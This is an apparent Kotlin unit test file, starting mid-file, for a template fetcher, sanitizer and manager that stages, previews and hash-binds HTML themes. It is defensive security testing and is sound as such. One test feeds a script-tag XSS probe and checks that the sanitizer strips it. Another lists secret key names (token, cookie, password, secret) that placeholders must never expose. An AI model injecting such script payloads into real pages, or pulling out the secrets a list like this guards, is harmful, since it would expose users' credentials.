        assertTrue(r1 is TemplateFetchResult.Rejected)
        assertFalse((r1 as TemplateFetchResult.Rejected).reason.contains(marker))

        val r2 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(ok("<p>x</p>", ct = "application/x-$marker")),
        )
        assertFalse((r2 as TemplateFetchResult.Rejected).reason.contains(marker))

        val r3 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(RawResponse(302, null, "https://user:$marker@example.com/", ByteArray(0))),
        )
        assertFalse((r3 as TemplateFetchResult.Rejected).reason.contains(marker))

        // Report entries are bounded tokens, not attacker free text.
        val r4 = render("<style>$marker!!{color:red}.a{$marker!!!}</style><div>t</div>")
        assertFalse(r4.report.strippedCss.any { it.contains(marker) })
        assertFalse(r4.report.strippedTags.any { it.contains(marker) })
    }

    // ---- completion: samples / catalog / update / file import -------

    @Test fun sampleTemplatesSanitizeCleanAndEnable() {
        assertTrue(SAMPLE_TEMPLATES.size >= 2)
        val full = data(
            "note" to "示例账号", "email" to "name@example.com",
            "cfId" to "0123456789abcdef0123456789abcdef",
            "workersUsed" to "37214", "workersLimit" to "100000",
            "quotaPercent" to "37.2", "kvReadsUsed" to "1204",
            "kvReadsLimit" to "100000", "kvWritesUsed" to "86",
            "kvWritesLimit" to "1000", "d1RowsRead" to "50210",
            "d1RowsWritten" to "1930", "r2BytesUsed" to "734003200",
            "storageBytesUsed" to "1048576",
        )
        for (sample in SAMPLE_TEMPLATES) {
            val r = TemplateSanitizer.render(sample.html, full)
            assertTrue(
                "${sample.id} not clean: ${r.report}",
                r.report.isClean,
            )
            assertFalse(r.html.contains("{{"))
            assertTrue(r.html.contains("示例账号"))
            assertTrue(r.html.contains("37.2"))
            assertFalse(sample.html.contains("<script", ignoreCase = true))
            assertFalse(sample.html.contains("url(", ignoreCase = true))
            // Same path as fetched templates: validate, stage,
            // preview, hash-bound enable.
            val result = sample.candidate()
            assertTrue(result is TemplateFetchResult.Ok)
            val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
            val cand = (result as TemplateFetchResult.Ok).candidate
            assertEquals(sample.sha256, cand.sha256)
            assertTrue(mgr.stage(cand))
            val bound = mgr.previewBound(full)
            assertNotNull(bound)
            assertEquals(BUILTIN_TEMPLATE_ID, mgr.state().enabledId)
            assertTrue(mgr.enableStaged(bound!!.sha256))
            assertEquals(cand.id, mgr.state().enabledId)
            assertEquals(sample, sampleTemplateForSha(cand.sha256))
        }
    }

    @Test fun placeholderCatalogMatchesAllowlistExactly() {
        val keys = TemplatePlaceholderCatalog.entries.map { it.key }
        assertEquals(TemplateData.ALLOWED_KEYS, keys.toSet())
        assertEquals(keys.size, keys.toSet().size)
        for (doc in TemplatePlaceholderCatalog.entries) {
            assertTrue(doc.meaning.isNotBlank())
            assertTrue(doc.example.isNotBlank())
            assertEquals("{{" + doc.key + "}}", doc.token)
            assertEquals(doc.key in TemplateData.NUMBER_KEYS, doc.isNumber)
            assertEquals(
                doc.key in TemplateData.TEXT_KEYS, !doc.isNumber,
            )
        }
        // No secret key can ever be documented into existence.
        for (secret in listOf("token", "cookie", "password", "secret")) {
            assertNull(TemplatePlaceholderCatalog.docFor(secret))
        }
    }

    private fun fetchedCandidate(url: String, html: String): TemplateCandidate {
        val r = TemplateFetcher.fetch(url, transport(ok(html)))
        assertTrue(r is TemplateFetchResult.Ok)
        return (r as TemplateFetchResult.Ok).candidate
    }

    @Test fun updateCheckDecisionSameAndDifferent() {
        val url = "https://example.com/theme.html"
        val current = fetchedCandidate(url, "<div>V1 {{note}}</div>")
        val same = fetchedCandidate(url, "<div>V1 {{note}}</div>")
        val newer = fetchedCandidate(url, "<div>V2 {{note}}</div>")
        assertTrue(
            TemplateUpdateChecker.decide(current, same) is
                TemplateUpdateCheck.UpToDate,
        )
        val avail = TemplateUpdateChecker.decide(current, newer)
        assertTrue(avail is TemplateUpdateCheck.UpdateAvailable)
        avail as TemplateUpdateCheck.UpdateAvailable
        assertEquals(newer.sha256, avail.candidate.sha256)
        assertEquals(current.sha256, avail.currentSha256)
        assertFalse(avail.wasPinned)
        val pinned = current.copy(pinnedSha256 = current.sha256)
        val availPinned = TemplateUpdateChecker.decide(pinned, newer)
        assertTrue(
            (availPinned as TemplateUpdateCheck.UpdateAvailable).wasPinned,
        )
    }

    @Test fun updateCheckStagesPreviewNeverAutoEnables() {
        val url = "https://example.com/theme.html"
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        val v1 = fetchedCandidate(url, "<div>V1</div>")
        assertTrue(mgr.stage(v1))
        assertTrue(mgr.enableStaged(mgr.previewBound(data())!!.sha256))
        assertEquals(v1.id, mgr.state().enabledId)

        // Source now serves V2: staged for preview, enabled stays V1.
        val check = mgr.checkForUpdate(
            transport(ok("<div>V2</div>")),
        )
        assertTrue(check is TemplateUpdateCheck.UpdateAvailable)
        assertEquals(v1.id, mgr.state().enabledId)
        assertEquals(v1.sha256, mgr.state().custom!!.sha256)
        val staged = mgr.stagedCandidate()
        assertNotNull(staged)
        assertTrue(staged!!.html.contains("V2"))
        // Explicit preview + enable is still required and works.
        assertTrue(mgr.enableStaged(mgr.previewBound(data())!!.sha256))
        assertTrue(mgr.state().custom!!.html.contains("V2"))

        // Up to date: nothing staged, nothing changed.
        val again = mgr.checkForUpdate(transport(ok("<div>V2</div>")))
        assertTrue(again is TemplateUpdateCheck.UpToDate)
        assertNull(mgr.stagedCandidate())

        // Fetch failure: rejected, enabled untouched.
        val failed = mgr.checkForUpdate(
            transport(RawResponse(500, "text/html", null, ByteArray(0))),
        )
        assertTrue(failed is TemplateUpdateCheck.Rejected)
        assertTrue(mgr.state().custom!!.html.contains("V2"))
    }

    @Test fun updateCheckNoSourceForLocalOrMissing() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        assertTrue(
            mgr.checkForUpdate(transport(ok("<div>x</div>"))) is
                TemplateUpdateCheck.NoSource,
        )
        val local = (TemplateFetcher.validateBody(
            "<div>LOCAL</div>".toByteArray(Charsets.UTF_8), null,
        ) as TemplateFetchResult.Ok).candidate
        assertTrue(mgr.stage(local))
        assertTrue(mgr.enableStaged(mgr.previewBound(data())!!.sha256))
        assertTrue(
            mgr.checkForUpdate(transport(ok("<div>y</div>"))) is
                TemplateUpdateCheck.NoSource,
        )
        assertNull(mgr.stagedCandidate())
    }

    @Test fun fileImportSizeAndTypeGuards() {
        val html = "<div>{{note}}</div>".toByteArray(Charsets.UTF_8)
        fun rejected(r: TemplateFetchResult) =
            assertTrue(r is TemplateFetchResult.Rejected)
        rejected(TemplateFileImport.validate("t.html", "text/html", ByteArray(0)))
        val big = ByteArray(TemplateLimits.MAX_SOURCE_BYTES + 1) { 'a'.code.toByte() }
        rejected(TemplateFileImport.validate("t.html", "text/html", big))
        rejected(TemplateFileImport.validate("t.exe", null, html))
        rejected(TemplateFileImport.validate("t.zip", "application/zip", html))
        rejected(TemplateFileImport.validate("t.html", "application/pdf", html))
        rejected(
            TemplateFileImport.validate(
                "t.html", "image/png", html,
            ),
        )
        for ((name, mime) in listOf(
            "t.html" to "text/html",
            "t.htm" to "text/html; charset=utf-8",
            "t.txt" to "text/plain",
            "t.HTML" to null,
            null to "application/octet-stream",
            null to null,
            "noext" to "text/html",
        )) {
            val r = TemplateFileImport.validate(name, mime, html)
            assertTrue("$name/$mime -> $r", r is TemplateFetchResult.Ok)
            assertNull((r as TemplateFetchResult.Ok).candidate.sourceUrl)
        }
        // Content gate still applies: BOM/control bytes reject even
        // with a friendly name and MIME type.
        rejected(
            TemplateFileImport.validate(
                "t.html", "text/html",
                byteArrayOf(0xEF.toByte(), 0xBB.toByte(), 0xBF.toByte()) + html,
            ),
        )
        // Script in an imported file is inert: validate passes, the
        // sanitizer strips it at preview/render like any template.
        val evil = TemplateFileImport.validate(
            "t.html", "text/html",
            "<script>alert(1)</script><div>ok</div>"
                .toByteArray(Charsets.UTF_8),
        )
        assertTrue(evil is TemplateFetchResult.Ok)
        val rendered = TemplateSanitizer.render(
            (evil as TemplateFetchResult.Ok).candidate.html, data(),
        )
        assertFalse(rendered.html.contains("alert"))
    }

    @Test fun exportRoundTripsIdenticalSha() {
        val cand = candidate("<style>.a{color:red}</style><div class=\"a\">{{note}}</div>")
        val name = TemplateFileImport.exportFileName(cand)
        assertTrue(name.endsWith(".html"))
        assertTrue(name.contains(cand.sha256.take(12)))
        val bytes = TemplateFileImport.exportBytes(cand)
        assertEquals(cand.html, String(bytes, Charsets.UTF_8))
        val back = TemplateFileImport.validate(name, "text/html", bytes)
        assertTrue(back is TemplateFetchResult.Ok)
        assertEquals(
            cand.sha256,
            (back as TemplateFetchResult.Ok).candidate.sha256,
        )
    }

    @Test fun sourceLabelHostOnlySampleAndLocal() {
        val remote = fetchedCandidate(
            "https://themes.example.com/a/b.html?token=hidden",
            "<div>x</div>",
        )
        assertEquals("themes.example.com", templateSourceLabel(remote))
        assertFalse(templateSourceLabel(remote).contains("hidden"))
        val local = (TemplateFetcher.validateBody(
            "<div>x</div>".toByteArray(Charsets.UTF_8), null,
        ) as TemplateFetchResult.Ok).candidate
        assertEquals("本地导入", templateSourceLabel(local))
        val sample = (SAMPLE_TEMPLATES[0].candidate()
            as TemplateFetchResult.Ok).candidate
        assertTrue(templateSourceLabel(sample).contains("内置样例"))
        assertTrue(
            templateSourceLabel(sample).contains(SAMPLE_TEMPLATES[0].label),
        )
    }

    @Test fun stageStoredCustomReEnablesThroughPreview() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        assertFalse(mgr.stageStoredCustom())
        val cand = candidate("<div>SAVED</div>")
        assertTrue(mgr.stage(cand))
        assertTrue(mgr.enableStaged(mgr.previewBound(data())!!.sha256))
        mgr.rollbackToBuiltin()
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.state().enabledId)
        assertNotNull(mgr.state().custom)
        // Saved-but-disabled: stage + preview, still not enabled
        // until the explicit hash-bound enable.
        assertTrue(mgr.stageStoredCustom())
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.state().enabledId)
        val bound = mgr.previewBound(data())
        assertNotNull(bound)
        assertTrue(mgr.enableStaged(bound!!.sha256))
        assertEquals(cand.id, mgr.state().enabledId)
    }
}
